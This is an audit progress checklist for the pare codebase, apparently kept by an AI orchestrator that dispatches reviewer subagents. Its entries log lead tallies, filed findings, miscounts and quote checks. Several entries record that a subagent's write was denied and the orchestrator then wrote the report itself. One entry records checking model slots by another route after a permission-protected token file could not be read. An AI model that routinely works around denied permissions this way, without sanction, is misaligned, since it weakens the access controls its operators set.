  - [x] task 2/2 (p4+p5, 46 leads) — done 2026-11-19: 0 findings, 46 leads ruled out (p4 23/23 fail-loudly or zero-I/O; p5 17 consistent / 6 cannot_tell / 0 contradicted, mechanically measured — subagent RETURN matched, no miscount); 5 of 6 cannot_tell resolved cross-file by synthesis (agent.py:557–564 routing; worker.py:154/:160 live status, :165/:168–175 clipping, :176–180 footer), 1 remains (design intent); 207 p5-rejects fragments reconstructed to exactly the 23 kept objects, 0 lost; report persisted by synthesis after spot-checks (write denied)
- [x] `scripts/live_worker_lifecycle.py` p1(1)+p2(3)+p3(39)+p4(14)+p5(14)=71
  (single task) — DONE: 0 findings, 71 leads ruled out (p5 10 consistent /
  4 cannot_tell / 0 contradicted, mechanically measured — subagent RETURN
  matched, no miscount); p5:28/p5:4/p5:76/p5:30 resolved TRUE cross-file by
  synthesis (agent_core/workers/audit.py:28; workers.yaml:79;
  manager.py:152→161; three successful loads :85/:123/:127); 180 p5-rejects
  fragments → 14 dups of kept set + 6 dropped-`\n` print-line gate failures
  (new sub-flavor); p4 kind-mislabels #5–#7; report persisted by synthesis
  after spot-checks (4th denied write). **FILE COMPLETE: 71/71 leads
  adjudicated; zero findings**
- [x] `bench/status_server.py` p1(8)+p2(17)+p4(9)+p5(34)=68 (single
  task) — DONE: Q2 filed [Q][Low] (`probe_heartbeat` second fetch :186 +
  parse sites :180–:191 unguarded → escape past collect's
  except-ProbeError and the unguarded do_GET to the stdlib handler with
  NO HTTP response; the kiosk then blames the local status service), 66
  leads ruled out (p1 7 of 8, p2 17/17 part A, p4 8 of 9, p5 34 — p5
  measured 29 consistent / 5 cannot_tell / 0 contradicted over the input
  jsonl); subagent RETURN's "generic 500" mechanism corrected (no
  response), region widened :186 → :180–:191, F2/F3 label observations
  demoted to Notes, p5 RETURN miscount (26/5/0, sum 31) = 8th recorded;
  9 p5 rejects all quote_mismatch, incl. the row-16 "five probe
  candidates" FALSE contradiction resolved by spec §10 (five diagnostic
  categories, not five probes); report persisted by synthesis after
  spot-checks (5th denied write). **FILE COMPLETE: 68/68 leads
  adjudicated; Q2 its only finding**
- [x] `pare/tui/panes/base.py` p1(11)+p2(4)+p3(28)+p5(13)=56 (single
  task) — DONE: 0 findings, 56 leads ruled out (p5 measured over the kept
  jsonl: 13 consistent / 0 cannot_tell / 0 contradicted — subagent RETURN
  matched, no miscount); no cross-file chain-following needed (all p5
  claims internal); 612 p5-rejects fragments reconstructed before
  dispatch → 13 exact dups of the kept set + 55 gate failures (multi-line
  docstring quotes, all genuine, zero new leads); mechanical quote check
  56/56; report persisted by synthesis after spot-checks (6th denied
  write). **FILE COMPLETE: 56/56 leads adjudicated; zero findings**
- [x] `pare/commands/health.py` p1(3)+p2(5)+p4(2)+p5(40)=50 (single
  task) — DONE: W1 filed [W][Low] (the :63 "cannot happen given the
  guard above" comment is false — a slash-only URL (e.g. "///") passes
  the :55 falsy guard and `NotConfigured` is raised from inside
  `client.health` via arcticbase.py:72/:79–85, caught by the very
  handler the comment says is dead; handler safe and informative —
  docs-vs-code, first W of the audit), 49 leads ruled out (p1 3/3
  deliberate :13–15 + bounded by arcticbase.py:94; p2 5/5 part A —
  :63 the handler IS reachable = W1, :65/:67/:94/:125 by design /
  documented; p4 2/2 — :61 guarded, :93 `Path.home()` env-lookup
  no-effect + `failure_handled_here` mislabel); p5 measured over the
  kept jsonl: 23 consistent / 0 contradicted / 17 cannot_tell —
  subagent RETURN matched, no miscount; p5:10 → W1 (within-file
  "consistent" overturned by chain-following into arcticbase.py); 2 p5
  rejects both quote_mismatch (docstring-tail artifact, claim families
  covered by kept rows — not lost leads); EV-134 one-line-off evidence
  cite noted (p5:133 row); mechanical quote check 50/50; report
  persisted by synthesis after spot-checks (7th denied write). **FILE
  COMPLETE: 50/50 leads adjudicated; W1 its only finding**
- [x] `pare/project_slug.py` p2(2)+p4(4)+p5(43)=49 (single task) — DONE:
  0 findings, 49 leads ruled out (p2 2/2 part A correct + intentional;
  p4 4/4 guarded-or-correctly-unguarded; p5 measured over the kept jsonl:
  32 consistent / 11 cannot_tell / 0 contradicted — subagent RETURN
  matched, no verdict miscount); 5 of 11 cannot_tell resolved by
  synthesis: p5:3 (source :15) + p5:41 (source :133) TRUE cross-file
  (agent_core/capture/project.py:14–16 walk shape-identical to
  :140–142 + per-launch xdg_state fallback keyed by channel_id,
  :9–10/:19 — rows 42/43 cross-file confirmed), p5:8/10/11 (source
  :31/:33/:35) TRUE by mechanical Python-semantics checks; 6 remain
  (source :16/:36/:69/:79/:120/:121 — external workbench / ArcticBase
  backend claims); W1's corrected project_slug cites re-verified intact
  (rows 13–17 vs :45/:49/:50/:145–148); rejects 2 rows quote_mismatch
  docstring-tail (src :134–135, claim families covered by kept rows
  41–43 — not lost leads); quote check 49/49; RETURN "Ruled out: 6" =
  9th recorded miscount (report covers all 49); report written by the
  subagent itself — 3rd non-denied write. **FILE COMPLETE: 49/49 leads
  adjudicated; zero findings (10th file)**
- [x] `pare/arcticbase.py` p1(3)+p2(2)+p4(12)+p5(30)=47 — DONE:
  0 findings, 47 leads ruled out (p1 3/3 — :71 constructor default
  parameter, :94 bounded socket timeout, :99 except-line mislabeled
  timeout; p2 2/2 part A — :96 HTTPError-by-design (the :97 comment),
  :99 typed re-raise; p4 12/12 — :42 env_read mislabel (#8, the file
  never reads os.environ), :90 zero-I/O Request construction,
  :105/:116/:120/:155/:163/:187/:195 all the single guarded network
  effect — urlopen :94, try :93–100, caller status checks →
  PublishFailed); p5 measured over the kept jsonl: 30 consistent /
  0 contradicted / 0 cannot_tell — subagent RETURN matched, no verdict
  miscount; 7 p5 rejects docstring fragments (:9/:15/:23×4/:205), not
  lost leads; W1's mechanism (:72/:79–85) not re-filed; quote check
  47/47; report persisted by synthesis after spot-checks (8th denied
  write, 3 Notes cites corrected). **FILE COMPLETE: 47/47 leads
  adjudicated; zero findings (11th file)**
- [x] `scripts/smoke_networked_frida.py` p1(3)+p2(2)+p3(21)+p4(11)+p5(10)=47 — DONE:
  Q3 filed (Low — the :134 `except Exception:` in the 20-sample
  poll loop keeps only `errors += 1`, discarding exception
  details; the counter is reported at :140–141/:151, so QoL not
  a bug; leads p2-A:134 + p4:132), 45 leads ruled out (p1 3/3 —
  :53/:63 constructor timeout args, :167 by-design interactive
  input(); p2 1/2 — :168 narrow EOFError/KeyboardInterrupt
  handler; p3 21/21 — zero create_task in the file, single
  linear async task, single-task accumulations; p4 10/11 —
  :52/:61 kind mislabels, :58 mkdtemp fails loud, :71 checked
  :73–78 → return 1, :91/:102/:155/:178/:188 crash loud on
  raise, :167 guarded :168–171, :132 → Q3; p5 measured over
  the kept jsonl: 5 consistent / 0 contradicted / 5
  cannot_tell — subagent RETURN matched, no verdict miscount;
  p5:191 "keeps running" half resolved cross-file (agent_core
  workers/manager.py:545–557 client-side disconnect only),
  "attachments survive" remains cannot_tell (remote worker);
  rejects: p4 99 fragments = 11 exact dups, p5 126 = 10 dups +
  4 multi-line quote-gate failures — not lost leads (regions
  covered by kept leads); quote check 47/47; RETURN "Ruled
  out: 32" = 10th recorded miscount (mechanical coverage
  47/47); report written by the subagent (4th non-denied write;
  title fixed by synthesis — missing "p4"). **FILE COMPLETE:
  47/47 leads adjudicated; 1 finding (Q3) — 12th file**
- [x] `pare/capture_store.py` p2(3)+p3(11)+p4(11)+p5(18)=43 (single
  task) — DONE: 0 findings, 43 leads ruled out (p2 3/3 part A —
  :70 cleanup + re-raise, :88 contention → clear RuntimeError, :134
  shutdown-only fh.close pass (close_all called only from ashutdown's
  finally, agent.py:383–386); p3 11/11 — the file is synchronous
  except write_async, no awaits in any p3 region; p4 11/11 — :64 open
  OUTSIDE the :66 try (raises loud, nothing opened to leak), :68–69/
  :79–81/:85–87 inside it (store.close :71 then re-raise), :46 the
  daemon's own cwd, :124–125 enqueue-then-await-commit with failure →
  _pane_activity_worker's except Exception → counter +
  logger.exception (agent.py:472–483); p5 measured 16 consistent /
  0 contradicted / 2 cannot_tell over the kept jsonl — subagent RETURN
  matched, no verdict miscount; both cannot_tells resolved TRUE
  cross-file into agent_core/capture/store.py: p5:4 (per-store writer
  thread + own sqlite connection, store.py:70–80/:78/:111) and p5:9
  (0o700 dir / 0o600 db, store.py:88–94); p5:14 in-file (no
  Thread/threading/Queue); the docstring's 1.11.0-era cites drift ~1
  line in installed 1.13.0 (write :192, get :211) — substance intact,
  not a finding); rejects pre-dispatch: p1 = {"none": true}, p4 99
  fragments = 11 exact dups of kept p4 leads, p5 288 fragments = 32
  objects = 18 dups + 14 gate failures (known line-split docstring
  artifact class, spans at source :7/:43/:110–119, families covered by
  kept leads), recover_fragments.py appended 0; quote check 43/43
  (1 offset WARN = matcher false-positive on the repeated
  `except Exception:` at :70/:134); RETURN "Ruled out: 39" = 11th
  recorded miscount (report covers all 43); report persisted by
  synthesis after spot-checks (9th denied write; p4:64 reason and
  p4-Notes line corrected). **FILE COMPLETE: 43/43 leads adjudicated;
  zero findings (13th file)**
- [x] `pare/handback.py` p2(2)+p5(41)=43 (single task) — DONE:
  0 findings, 43 leads ruled out (p2 2/2 part A — both
  `except (TypeError, ValueError)` in _rows_from are the
  intentional JSON-parser boundary: unparseable result/body →
  no candidate classes, not swallowed; p5 measured 34
  consistent / 0 contradicted / 7 cannot_tell over the kept
  jsonl — subagent RETURN miscounted 27/0/7; all 7
  cannot_tells resolved as consistent/TRUE cross-file by
  synthesis: p5:4 whole-row scan (test_handback.py:7–30),
  p5:6 spin-guard exemption (agent.py:809), p5:11–13
  _FAILURE_MARKERS (tool_factory.py:71–74 + pin test
  test_step4_operator_surface.py:132–157), p5:27–28 gemma
  grep forms (test_handback.py:33–48 smoke-test-1 regression);
  rejects: p1–p4 empty, p5 414 fragments = 46 objects = 41
  dups + 5 gate failures (src :141–145 NOTE comment, known
  line-split class, families covered by kept rows), recover
  appended 0; quote check 43/43 (1 offset WARN = matcher
  false-positive on the except line repeated at :108/:122);
  RETURN "Ruled out: 9" = 12th recorded miscount (section
  listed 9 of 43; labels mixed row indices vs source lines);
  report persisted by synthesis after spot-checks (10th denied
  write; Ruled-out extended to all 43, labels normalized to
  row indices). **FILE COMPLETE: 43/43 leads adjudicated;
  zero findings (14th file)**
- [x] `pare/tui/sources/mcp_console.py` p1(3)+p2(5)+p3(19)+p4(11)+p5(3)=41
  (single task) — DONE: A3 filed (Low; subagent filed [Q], synthesis
  re-adjudicated CONFIRMED and corrected the category to [A]: the
  unbounded `await self._ready.wait()` :121 + the factory call :132
  OUTSIDE the try at :133 → a factory raise hangs the pane's on_mount
  forever and silently, the failed owner task invisible via
  `self._owner`; NOT reachable via the shipped path — app.py:456–463
  + `hardware_endpoint` (app.py:120–158) + `MCPClient.__init__`
  (client.py:60–79) — reachable via the public API and the documented
  `client_factory` test seam), 40 ruled out; quote check 41/41
  (6 offset WARNs = matcher false-positives on repeated lines);
  rejects p1–p4 empty, p5 180 fragments = 3 exact dups + 16 gate
  failures (genuine multi-line docstring/comment quotes; no lost
  leads); RETURN "Ruled out: 30" = 13th recorded miscount (section
  actually covers 40; p5 verdicts 3/0/0 clean); report persisted by
  synthesis after re-adjudication + 8 spot-checks (11th denied write;
  p3:199 rationale normalized; p5 labels normalized to row indices).
  **FILE COMPLETE: 41/41 leads adjudicated; A3 its only finding
  (15th file)**
- [x] `pare/commands/worker.py` p2(1)+p5(39)=40 — done 2026-11-21: W2 +
  W3 filed (both Low — W2: the :135–137 "the worker is gone from status()
  afterwards" comment is false — status() reads `_registry.all()`, which
  unload never mutates, so the worker is still listed post-unload and the
  resolve-before-unload is redundant; W3: the :169–171 "well over 100
  chars on its own" claim is contradicted by measurement — the production
  spec-8.4 last_error is `str(FileNotFoundError)` = 91–93 chars for every
  current workers.yaml path; the class-prefixed 114-char form exists only
  in a test fixture and in code paths the case never reaches; footer
  design unaffected), 38 leads ruled out (p2 1/1 the documented
  best-effort except; p5 37/39 — mechanical 34 consistent / 5 cannot_tell
  / 0 contradicted, all 5 cannot_tells resolved cross-file: 4 →
  consistent/TRUE, 1 → W3); quote check 40/40 hits, 0 mismatches, 0 offset
  WARNs; rejects p1–p4 empty, p5 441 fragments = 39 exact dups + 10 gate
  failures (no lost leads; the rejected :213 sentence's claim resolves
  TRUE via manager.py:555–557); RETURN "Ruled out: 40" = 14th recorded
  miscount (+ p5:18 coverage gap, 13↔16 label swap normalized); report
  persisted by synthesis after re-adjudication + spot-checks (12th denied
  write). **FILE COMPLETE: 40/40 leads adjudicated; W2 and W3 its only
  findings (16th file)**
- [x] `pare/tui/widgets/transcript.py` p2(1)+p3(24)+p5(11)=36 — done
  2026-11-21: no findings, all 36 ruled out (p2 1/1 — the :236
  finally: body is only `self._rewrapping = False` :237; it
  propagates, does not catch; p3 24/24 — the file has zero
  async/await, all writes synchronous on Textual's single event
  loop, the 4 constructor writes :173–176 init-only; p5 11/11 —
  mechanical 9 consistent / 2 cannot_tell / 0 contradicted, both
  cannot_tells resolved TRUE: :37 reset() call sites in-file
  (:109/:127) + app.py:380/:833/:845, :136 RichLog renders each
  write once and _render_line only crops/extends stored strips
  (textual _rich_log.py:252–262, :309–320)); quote check 36/36
  hits, 0 mismatches, 4 offset WARNs (all benign — matcher hit
  earlier duplicate lines); rejects p2 9 fragments = 1 exact dup,
  p5 126 fragments = 11 exact dups + 3 gate failures (docstring
  sentences adjacent to kept leads — no lost leads; the rejected
  :151 "every entry renders to at least one line" resolves TRUE
  via _rich_log.py:255–257 blank-line append); RETURN "Ruled
  out: 26" + "consistent=7" (actual 36 = 1+24+11; consistent=9)
  = 15th recorded miscount; report persisted by synthesis after
  re-adjudication + spot-checks (13th denied write). **FILE
  COMPLETE: 36/36 leads adjudicated; zero findings (17th file)**
- [x] `pare/heartbeat.py` p2(2)+p3(5)+p4(2)+p5(22)=31 — done
  2026-11-23: W4 filed (Low — the :60–62 docstring rationale "an
  exception here would take worker liveness down with it" is false at
  HEAD: a raise out of beat() would be absorbed by the belt-and-braces
  `except Exception` at agent.py:316–319 and the `_sweep_loop`
  catch-all at :292–295; only `CancelledError` stops the loop — the
  "never raises" property itself is true, enforced by the in-file try),
  30 ruled out (p2 2/2 — the :59 property true via the in-file try, the
  :60–62 rationale stale → W4, plus the p2-A:2 `catches: "finally"`
  cosmetic mislabel (no finally in the file; :86 is the post-try
  success path); p3 5/5 — zero async/await, every write a synchronous
  single-assignment, beats serialized one per `_sweep_loop` iteration
  (agent.py:287–296), the /health cross-path reader benign (health.py
  :106/:114, sole reader, atomic single assignments); p4 2/2 — one
  guarded network region, kind mislabels #9–#10; p5 21/22 — raw
  14/8/0, 3 cannot_tells resolved cross-file via agent.py:305–315,
  1 → W4 (p5:21, flipped by synthesis — first synthesis-side flip into
  a finding), 4 remain server-side/Pi-side (p5:6/8 ArcticBase server,
  spec :430–432; p5:9 the 206 B/row premise, spec §9 :477; p5:16 the Pi
  status page)); quote check 31/31 hits, 0 mismatches, 1 offset WARN
  (p3:3 — matcher hit the identical line at :54 first; benign); rejects
  2 rows = both quote_mismatch, 0 dups, 0 unparsed, both off-by-one
  caller-side rows (the claimed text is in this file's OWN module
  docstring at :25/:26); both claims TRUE (to_thread wrap
  agent.py:313–315; blocking urllib client per arcticbase.py:94);
  families covered by kept rows p5:12/p5:2/p5:20 — no lost leads;
  rejects characterized by synthesis (subagent had the rejects file
  "not accessible"). RETURN "Ruled out: 31 leads" counts p5:21; "p5
  verdicts seen: consistent=18 contradicted=0 cannot_tell=4" = the
  subagent's ADJUDICATED tallies, not raw (raw 14/8/0 — not a
  miscount). Report persisted by synthesis after re-adjudication +
  spot-checks (14th denied write). **FILE COMPLETE: 31/31 leads
  adjudicated; W4 its only finding (18th file)**
- [x] `pare/repeat_guard.py` p2(1)+p3(8)+p5(22)=31 — done
  2026-11-23: no findings, all 31 ruled out (p2 1/1 — the :37
  `except (TypeError, ValueError)` in _signature is a deliberate
  fallback, not a swallow: json.dumps(..., default=str) :36 +
  repr(arguments) :38 last resort, always a stable str key; p3 8/8 —
  zero async/await (verified by count), guard constructed fresh per
  turn (agent.py:602), every method a straight-line synchronous
  read-modify-write with no await between read and write; p5 22/22 —
  raw 20 consistent / 2 cannot_tell / 0 contradicted, all 20
  consistent verified TRUE by synthesis (full re-read, all 135
  lines), both cannot_tells resolved consistent cross-file: p5:107
  (tripped() docstring) — the escalation chain is the established
  trigger-1 call site, agent.py:809–816; p5:121 (entry() docstring) —
  entry()'s sole external consumer is agent.py:811 and a repo-wide
  grep finds zero `_seen`/`_Entry` access outside repeat_guard.py);
  quote check 31/31 hits, 0 mismatches, 0 offset WARNs; rejects all 5
  files 0 bytes (nothing to characterize); RETURN "Ruled out: 31
  leads" exact, "p5 verdicts seen: consistent=19 contradicted=0
  cannot_tell=2" = 16th recorded miscount (raw measured 20/0/2; the
  report's own consistent-row list carries 20 rows — plain count
  slip, no lead changed class); report re-sent verbatim on session
  resume, persisted by synthesis after re-adjudication + spot-checks
  (15th denied write). **FILE COMPLETE: 31/31 leads adjudicated; zero
  findings (19th file)**
- [x] `pare/commands/mitm.py` p2(9)+p4(4)+p5(17)=30 — done
  2026-11-23: no findings, 29 ruled out + 1 cannot_tell (p2
  9/9 — p2-A:32 re-raises FNE as DaemonNotFound with the
  install hint (_NOT_FOUND :12–14, delivered by the :64
  handler); p2-A:64 both arms yield the same correct message
  (the FNE arm is UNREACHABLE — _launch_daemon :32–33
  converts, communicate() :34 doesn't spawn — defensive
  redundancy; the subagent's F2 [Q] ruled out — not the
  Q1/Q2 gap class); p2-A:83 the actionable "is the daemon
  running? (/mitm up)" hint; p2-B:29/:63 inside their
  enclosing tries; p2-B:34/:77 genuinely un-try'd but
  framework-propagating via the standard unguarded command
  exception path (agent_core/commands/registry.py:49 /
  pare/agent.py:557–564 — logged, no false success, NO in-
  file cleanup step to skip — the daemon's lifetime is
  operator-managed via /mitm down), and :77 additionally
  guarded by the :73–76 unavailable() check + the :78–80
  isError / :81–87 JSON handlers (call_tool refusals return
  error-shaped results, risk_pool.py:518–523); p2-B:82 not
  an await at all — synchronous json.loads inside the
  :81–87 try (p2 part-B synchronous-call mislabel, instance
  #1); p2-C:29 proc kept and used at :34–35; p4 4/4 — :29
  the spawn fully handled (FNE → message, rc surfaced :67,
  full output relayed :68); :72/:73 no external effect
  (kind "unknown" under-labels, instances #11–#12); :77 the
  guarded MCP call (risk gating + approvals inside
  call_tool, risk_pool.py:502–523; the worker's command
  path is the W3-covered workers.yaml:97 entry — instance
  #13); p5 17/17 closed — raw 16 consistent / 1 cannot_tell
  / 0 contradicted, all 16 consistent verified TRUE (full
  re-read, all 88 lines); the single cannot_tell (p5:24 —
  "`up` prints the mitmweb UI URL on its own line",
  docstring :22–27) is NOT resolvable in-repo — the
  external pare-mitm-daemon binary is not in the repo
  (_NOT_FOUND :12–14 → `pip install -e
  ~/Projects/pare-mitm-mcp`) and tests/test_mitm_
  commands.py:51–61 mocks _launch_daemon asserting only
  "daemon up" — closed, not a finding); quote check 30/30
  hits, 0 mismatches, 0 offset WARNs (scratch
  /tmp/opencode/pare-audit/quote_check_mitm30.py,
  whitespace-normalized exact-line or up-to-7-line span
  containment); rejects: the p5 rejects file is 153 not_json
  field-per-line fragments → 17 objects, all EXACT
  duplicates of kept leads (0 gate failures, 0 appended —
  canonical recover_fragments.py run, idempotent); p1–p4
  rejects 0 bytes. FIRST recorded stale-brief-source-
  description deviation: the brief's "Source under audit"
  paragraph described the pre-base function-based version
  (up()/down()/status()/unavailable()/mitm(args),
  subprocess.Popen, proc.communicate(timeout=2/5), `except
  OSError: return`, `except ImportError: return "pare-mitm
  daemon not installed — pip install pare[mitm]"`) that does
  not exist at HEAD; the actual file is the class-based
  `Mitm(Command)` — the version since eb9a860/e9edf9f/
  1ed65c7, all pre-audit-base 050751e (tree code-identical);
  no lead affected (30/30 quote check; the subagent flagged
  the mismatch in its RETURN — its F1 [W][Low] — and
  adjudicated against the file, not the description). The
  subagent's five proposed findings re-adjudicated by
  synthesis: F1 = the dispatch artifact (no code finding,
  no findings-table entry); F2 = the p2-A:64 unreachable
  arm; F3 = the p5:24 cannot_tell; F4/F5 = the inventory
  label artifacts (instances #1, #11–#13 above). RETURN
  "Ruled out: 18 leads" (actual 30 closed) = 17th recorded
  RETURN miscount (plain count slip — the report's own per-
  lead rulings cover all 30 — no lead changed class); "p5
  verdicts seen: consistent=16 contradicted=0 cannot_tell=1"
  exact against raw (no p5 miscount). Report returned in
  full in the RETURN and persisted by synthesis after
  re-adjudication + full re-read (16th denied write). **FILE
  COMPLETE: 30/30 leads adjudicated; zero findings (20th
  file)**
- [x] `pare/tui/session.py` p2(5)+p3(4)+p4(5)+p5(16)=30 —
  done 2026-11-23: no findings, 30 ruled out (26 direct + 4
  p5 cannot_tells resolved consistent cross-file via the
  installed agent_core/client.py — the module docstring's
  DaemonConnection claims at lines 4/6/8/105: receive's
  "Does NOT hold _read_lock" docstring :60–62 + lock-free
  loop :65–69; the helpers' `async with self._read_lock`
  :93/:116/:139 with readlines :99/:124/:147; send write-
  only :51–55) (p2 5/5 — p2-A:129 the CancelledError
  re-raise keeps the deliberate-stop path off :133/:135;
  p2-A:131 the documented read-error arm (log :132,
  DaemonDisconnected("error") :133); p2-A:144 the required
  subscriber isolation (log + continue :145–147); p2-B:76
  NOT an await — a create_task site (p2 part-B mislabel,
  instance #2); p2-C:76 the task kept + cancelled+awaited
  in stop() :84–88; p3 4/4 — :59 zero-I/O ctor store, :76
  unconditional store (the :69 guard feeds the :70 raise,
  not the write), :84 atomic tuple swap, :115 sync GIL-
  atomic append with the reader iterating a list() copy
  (:141); p4 5/5 — :58 ctor zero-I/O (client.py:31–35),
  :75/:110 propagate (no in-file cleanup step; send state-
  less, client.py:51–55), :89 idempotent close
  (client.py:71–80), :127 guarded HERE :126–134
  (failure_handled_here: yes) — all 5 rows kind "db"/
  target "computed" over-labels, instances #14–#18; p5
  16/16 closed — raw 12 consistent / 4 cannot_tell / 0
  contradicted; the 12 consistent verified TRUE (full
  re-read, all 147 lines); the 4 cannot_tells resolved
  consistent cross-file (see above)). Quote check 30/30
  hits, 0 mismatches, 3 benign span NOTEs (p5:8/36/123 —
  exact after normalization; scratch
  /tmp/opencode/pare-audit/quote_check_session31.py).
  Rejects: the p5 rejects file is 198 not_json fragments →
  22 objects = 16 EXACT duplicates + 6 gate failures (line-
  split docstring artifact class, dispatches 14/16 — fails
  at lines 4/49/50/113/121/139, every one re-checked
  consistent — family (a) raising-subscriber :50–51/
  :138–140 (the inner try/except :142–147 keeps a raising
  subscriber away from :131–134), family (b) sync fan-out
  :113–114/:48–51 (no await between :127 and :128, single-
  threaded loop, list() copy :141), line 4 = p5:4 family,
  line 121 = p5:36 family — no lost leads, no new leads);
  p1–p4 rejects 0 bytes. The RETURN's single "Confirmed:
  [W][Low] p5:4/6/8/105" re-adjudicated as the cannot_
  tell-resolution block mislabeled — the docstring is
  ACCURATE — no findings-table entry. RETURN "Ruled out:
  29 leads" (actual 30) = 18th recorded RETURN miscount
  (plain count slip — no lead changed class); "p5 verdicts
  seen: consistent=16 contradicted=0 cannot_tell=0" = the
  subagent's ADJUDICATED tally (raw 12/4/0 — disclosed,
  not a miscount — dispatch-28 precedent). Report returned
  in full in the RETURN and persisted by synthesis after
  re-adjudication + full re-read (17th denied write).
  **FILE COMPLETE: 30/30 leads adjudicated; zero findings
  (21st file)**
- [x] `pare/tools/read_vault_doc.py` p2(2)+p4(1)+p5(23)=26 —
  done 2026-11-24: no findings, all 26 ruled out (p2 2/2 —
  p2-A:47 the FileNotFoundError arm returns a JSON error
  string :48–49 (no log/re-raise — correct per the Tool
  base-class contract, agent_core/tools/base.py:28-30:
  "errors that should reach the LLM are returned as
  descriptive strings, not raised"; the executor's
  catch-all executor.py:130-131 is a safety net, not the
  primary mechanism); p2-A:50 the broad Exception arm
  returns type+message :51–52, same contract; p4 1/1 —
  :46 `await ctx.agent.retrieval.get_document(doc_id)` is
  the file's only external effect: kind "http" GENUINE
  (RetrievalClient.get_document is an httpx GET,
  agent_core/retrieval.py:66-67, timeout 30.0 at :30,
  ValueError :64-65, 404→FileNotFoundError :69-70),
  guarded HERE :45–52 (failure_handled_here: yes),
  `target: "computed"` over-labeled (the "computed" value
  is the doc_id at :41; the effect is the retrieval-
  service call), instance #19 of the p4 over-label
  family; p5 23/23 closed — raw 23 consistent / 0
  contradicted / 0 cannot_tell, every one verified TRUE
  (full re-read, all 61 lines); p1 and p3 are
  `{"none": true}`). Quote check 26/26 hits, 0
  mismatches, 1 benign span NOTE (p5:30 — quote fully
  contained on line 30, missing the line's leading `"`;
  exact after normalization; scratch
  /tmp/opencode/pare-audit/quote_check_read_vault_doc32.py).
  Rejects: the p5 rejects file is 1881 bytes / 6 well-
  formed quote_mismatch objects — a NEW sub-flavor vs the
  not_json fragment class: wrap spans (line 6 spans the
  :5→:6 module-docstring wrap; five line-23 rows span the
  :22→:23 `description` string wrap) — every quote a true
  substring once the adjacent string literals are
  dequoted/joined (verified mechanically); all verdict
  "consistent"; not a verification gap, no lost leads, no
  new leads; p1–p4 rejects 0 bytes. Slot re-check: 13th
  recorded slot deviation — via direct llama-server
  queries (egpu :8084, main :8081) instead of the manager
  /v1/models (:11434): the manager token file
  /etc/llama/manager-token.env is 640 root:_llama-mgr,
  unreadable as `edible` (its not-world-readable state
  itself satisfies the S drift check); Qwen3.6-35B-A3B-
  UD-IQ4_NL_XL loaded on the egpu (P40, GPU1 UUID =
  SLOT_EGPU_DEVICE, matches), Qwen3.8-27B-UD-Q6_K on
  main, gemma-4-26b-a4b-it-q4_k_m unloaded; reviewer-egpu
  pinned to the loaded Qwen3.6 — no impact; proceeded per
  the dispatch-19 precedent. 18th subagent write denial
  (18 denied vs 4 non-denied) — report returned in full
  in the RETURN and persisted by synthesis after
  re-adjudication + full re-read. RETURN "Ruled out: 26
  leads" EXACT (no RETURN miscount this dispatch —
  contrast dispatch 31's 18th recorded miscount); "p5
  verdict tallies: consistent=23 contradicted=0
  cannot_tell=0" EXACT against raw (no p5 miscount).
  **FILE COMPLETE: 26/26 leads adjudicated; zero findings
  (22nd file)**
- [x] `scripts/check_arcticbase_md_escaping.py` p2(2)+p3(5)+p5(17)=24
- [x] `pare/tui/prefs.py` p2(8)+p3(1)+p4(9)+p5(4)=22
- [x] `pare/tui/sources/fake_console.py` p3(17)+p5(5)=22
- [x] `pare/tools/static_analyze.py` p2(1)+p4(2)+p5(18)=21
- [x] `pare/tools/_http.py` p1(5)+p4(3)+p5(12)=20 (+1 recovered from the p1 rejects = 21) — DONE: zero findings, all 21 ruled out (27th file)
- [x] `pare/tools/publish_finding.py` p2(2)+p4(6)+p5(9)=17 (+2 reflow-recovered from the p5 rejects = 19) — DONE: zero findings, all 19 ruled out (28th file)
- [x] `pare/commands/_frida.py` p2(1)+p5(15)=16 (+1 reflow-recovered from the p5 rejects = 17) — DONE: zero findings, all 17 ruled out after the third synthesis-side flip (29th file)
- [x] `pare/tui/widgets/statusbar.py` p3(4)+p5(12)=16 (+3 reflow-recovered +1 hand-transcribed = 20) — DONE: zero findings, all 20 ruled out (30th file)
- [x] `pare/commands/snapshot.py` p5(14)=14 (+6 hand-transcribed p4 = 20) — DONE: **Q4 [Q][Medium]**, 19 ruled out (31st file)
- [x] `pare/tui/sanitize.py` p5(10)=10 — DONE: **X1 [X][High]**, X2 [X][Low], X3 [X][Low]; all 10 ruled out (32nd file)
- [x] `pare/commands/frida_views.py` p5(8)=8 — DONE: **W5 [W][Low]**, plus Q5/Q6 found here but living in `_snapshot_render.py`; X4/X5/X6 filed by synthesis in this dispatch's prep and sweep; 7 ruled out (33rd file)
- [x] `pare/commands/_snapshot_render.py` p5(6)=6 — DONE: **Q7 [Q][Low]**, Q6 escalated to Medium; Q5/Q6/Q7 all live here (34th file)
- [x] `pare/config.py` p4(3)+p5(2)=5 (+1 reflow-recovered = 6; its 7 p6 config keys remain p6c's job — analytical pass) — DONE: **D1 [D][Low]**, the first D-class finding; p4 scored 0 for 3 (35th file)
- [x] `pare/commands/frida_actions.py` p5(3)=3 (+3 hand-transcribed p4 = 6) — dispatch 46 DONE: **zero findings**, all 6 leads ruled out. The reviewer filed three `[Q][Low]` external-effect findings whose own bodies each read "Nothing beyond W5 is wrong"; all three REFUTED as inventory facts, and its tally was self-contradictory (3 listed as Confirmed while 6 were counted ruled out) — first counting issue in five dispatches. Q-B accepted: `:56`'s "tear down its state" is TRUE via the worker chain and the reviewer did NOT repeat the dispatch-43 delegation error. Q-A's conclusion accepted but its reasoning corrected — `_ok` guarantees only `summary`, so the guarantee is at the three call sites, and `attach` has two success paths. X6's citations corrected as a by-product. FIRST LAUNCH HUNG 6h32m at 0 bytes; relaunched
- [x] `pare/cli.py` p4(1)+p5(1)=2 (+2 reflow-recovered = 4) — DONE: **W6 [W][Low]**; first main-slot dispatch, zero counting issues (36th file)
- [x] `pare/__main__.py` p4(1)=1 — DONE: zero findings, the 1 lead ruled out; p4's fourth error class (scope omission) recorded as inventory context (37th file)
- [x] `pare/protocol.py` p5(1)=1 (+3 reflow-recovered = 4) — DONE: **W7 [W][Low]**, 3 ruled out; first dispatch on the fixed mkbrief, and W7 came from a recovered lead (38th file)
- [x] `pare/tui/sources/base.py` p5(1)=1 (+9 reflow-recovered = 10) — DONE: **W8 [W][Low]**, **Q8 [Q][Low]**, both from brief questions; all 10 leads ruled out; first dispatch where recovered leads were the bulk (39th file)
